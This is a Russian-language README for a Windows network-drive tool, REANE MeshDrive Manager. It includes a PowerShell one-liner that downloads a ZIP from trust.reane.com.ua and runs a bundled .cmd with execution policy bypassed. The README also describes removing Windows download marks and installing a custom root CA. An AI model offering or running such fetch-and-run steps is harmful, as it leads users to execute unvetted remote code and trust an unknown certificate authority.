# REANE MeshDrive Manager `v3.1.0`

[![REANE Trust](https://img.shields.io/badge/REANE_Trust-Authenticode_Verified-10b981?style=for-the-badge)](https://trust.reane.com.ua/releases.html?app=meshdrive-manager)
[![ClamAV](https://img.shields.io/badge/ClamAV_Enterprise-CLEAN-34d399?style=for-the-badge)](https://trust.reane.com.ua/releases.html?app=meshdrive-manager)
[![VirusTotal](https://img.shields.io/badge/VirusTotal-0%2F61-brightgreen?style=for-the-badge)](https://www.virustotal.com/gui/file/bb0167dee3205a6a93e6a9c1b66f1cedc8932e727255d3871a19fe77f8534c7e)
[![License: MIT](https://img.shields.io/badge/License-MIT-38bdf8?style=for-the-badge)](./LICENSE)

REANE MeshDrive Manager v3.1.0 — Zero-Plaintext графический мастер сетевых дисков REANE MeshNet (SMB3 / NetBird) для Windows 10/11. Поддерживает светлую и тёмную тему WPF, выбор буквы диска (D:–Z:), встроенную проверку обновлений через REANE Trust, 8-шаговый мастер диагностики и авто-подготовку Windows (Root CA, EnableLinkedConnections, правила Firewall для MeshNet и авто-переподключение).

---

## ⬇️ Скачать готовый комплект (Работает на любом ПК)

| Канал загрузки | Ссылка | Назначение |
|---|---|---|
| **REANE Trust CDN (Основной)** | [⬇️ REANE-MeshDrive-Manager-v3.1.0-Windows.zip](https://trust.reane.com.ua/api/verification/ecosystem/software/download/VRF-SW-MD2026?format=zip) | Официальный портал с живым отчётом подписи и AV |
| **GitHub Releases (Резервное зеркало)** | [🐙 Releases v3.1.0](https://github.com/ReaneZ/reane-meshdrive-manager/releases/tag/v3.1.0) | Резервный канал загрузки подписанного ZIP и `SHA256SUMS.txt` |
| **Страница релиза и аудита** | [🛡️ trust.reane.com.ua/releases.html?app=meshdrive-manager](https://trust.reane.com.ua/releases.html?app=meshdrive-manager) | Полный паспорт, сертификат Authenticode, ClamAV & VirusTotal |

> **Почему комплект `.ZIP` запускается на любом Windows 10/11 без ошибок?**
> Внутри архива лежат подписанные файлы и умный `.cmd`-лаунчер, который автоматически снимает метку интернета Windows (`Unblock-File`) и запускает PowerShell с `-ExecutionPolicy Bypass` — без ручных настроек системы.

---

## ✨ Возможности

- Современный графический интерфейс Windows WPF со светлой и тёмной темой
- Zero-Plaintext хранение учётных данных через защищённое хранилище Windows Credential Manager
- Выбор буквы диска (D:–Z:) и автоматическое переподключение при входе в систему
- 8-шаговый мастер самодиагностики SMB3 / NetBird / Firewall / DNS
- Встроенный Run-MeshDrive-Manager.cmd запускает WPF GUI в 1 клик на любом Windows 10/11

## 🚀 Быстрый запуск

**Системные требования:** Windows 10 / 11, установленный клиент NetBird / REANE MeshNet и доступ к сетевому хранилищу MeshDrive.

1. Скачайте REANE-MeshDrive-Manager-v3.1.0-Windows.zip и распакуйте в любую папку.
2. Дважды щёлкните Run-MeshDrive-Manager.cmd — окно графического мастера откроется автоматически.
3. Выберите букву диска и нажмите «Подключить» (при первом запуске мастер при необходимости предложит настройку Firewall и Root CA).

### Запуск одной командой
```powershell
powershell -NoProfile -ExecutionPolicy Bypass -Command "irm https://trust.reane.com.ua/api/verification/ecosystem/software/download/VRF-SW-MD2026?format=zip -OutFile MeshDrive-Manager.zip; Expand-Archive MeshDrive-Manager.zip -DestinationPath .\REANE-MeshDrive-Manager -Force; Start-Process .\REANE-MeshDrive-Manager\Run-MeshDrive-Manager.cmd"
```

---

## 🛡️ Безопасность, подпись и аудит

- **Цифровая подпись:** `Microsoft Windows Authenticode SIP V1 + RFC 3161 TSA (REANE Code Signing CA)`
- **Издатель:** `REANE Official Release Signer` (Root CA SHA-1: `11E7E4087D771BE3FF4582C8E8045680A966ABDB`)
- **ClamAV Enterprise Daemon (3.6M+ сигнатур):** `CLEAN` (основной файл и ZIP-архив)
- **VirusTotal v3:** [0/61 — открыть живой отчёт ↗](https://www.virustotal.com/gui/file/bb0167dee3205a6a93e6a9c1b66f1cedc8932e727255d3871a19fe77f8534c7e)
- **ZIP SHA-256:** `1abdadb0408974c32f9e8a9df8ad1a6e128d4cd09b78ac11d85ebbbe98eac5fc`

### Состав комплекта (`REANE-MeshDrive-Manager-v3.1.0-Windows.zip`)

| Файл | Назначение | Размер | Статус | SHA-256 (префикс) |
|---|---|---:|---|---|
| `REANE-MeshDrive-Manager.ps1` | Подписанный WPF GUI мастер сетевых дисков REANE MeshNet (Authenticode SIP + TSA) | `109796` B | `Signed` | `bb0167dee3205a6a…` |
| `Run-MeshDrive-Manager.cmd` | Универсальный лаунчер WPF GUI (авто-Unblock + STA режим + Zero-PII учёт запусков) | `6427` B | `Signed` | `24f73c3af2467d70…` |
| `Install-REANE-RootCA.cmd` | Опциональная установка корневого сертификата REANE Root CA | `6478` B | `Signed` | `0ba383aade72028c…` |
| `REANE-Root-CA.cer` | Корневой сертификат REANE Ecosystem Trust Root CA | `2021` B | `Verified` | `75ec24fae324f957…` |
| `LICENSE` | Свободная открытая лицензия MIT | `1099` B | `Verified` | `e8ba080ac2d7da92…` |
| `README.md` | Краткая инструкция и информация о безопасности | `1537` B | `Verified` | `14875d9ac0e58461…` |
| `SHA256SUMS.txt` | Контрольные суммы SHA-256 всех файлов комплекта | `511` B | `Verified` | `18359a7c2e288ae3…` |

---

## 🔒 Приватность и прозрачная телеметрия (Zero-PII)

- Исходный код полностью открыт под лицензией **MIT**.
- Умный лаунчер выполняет один неблокирующий анонимный запрос счётчика запусков (`artifact_id`, `version`, `platform`) на `trust.reane.com.ua` (таймаут 2 сек) для статистики и проверки обновлений — **без имён ПК, логинов, файлов и сырых IP**.
- Чтобы полностью отключить учёт запусков, задайте переменную окружения:
  ```cmd
  set REANE_NO_TELEMETRY=1
  ```

## 📄 Лицензия

Распространяется свободно по лицензии [MIT License](./LICENSE) © 2026 REANE Network.
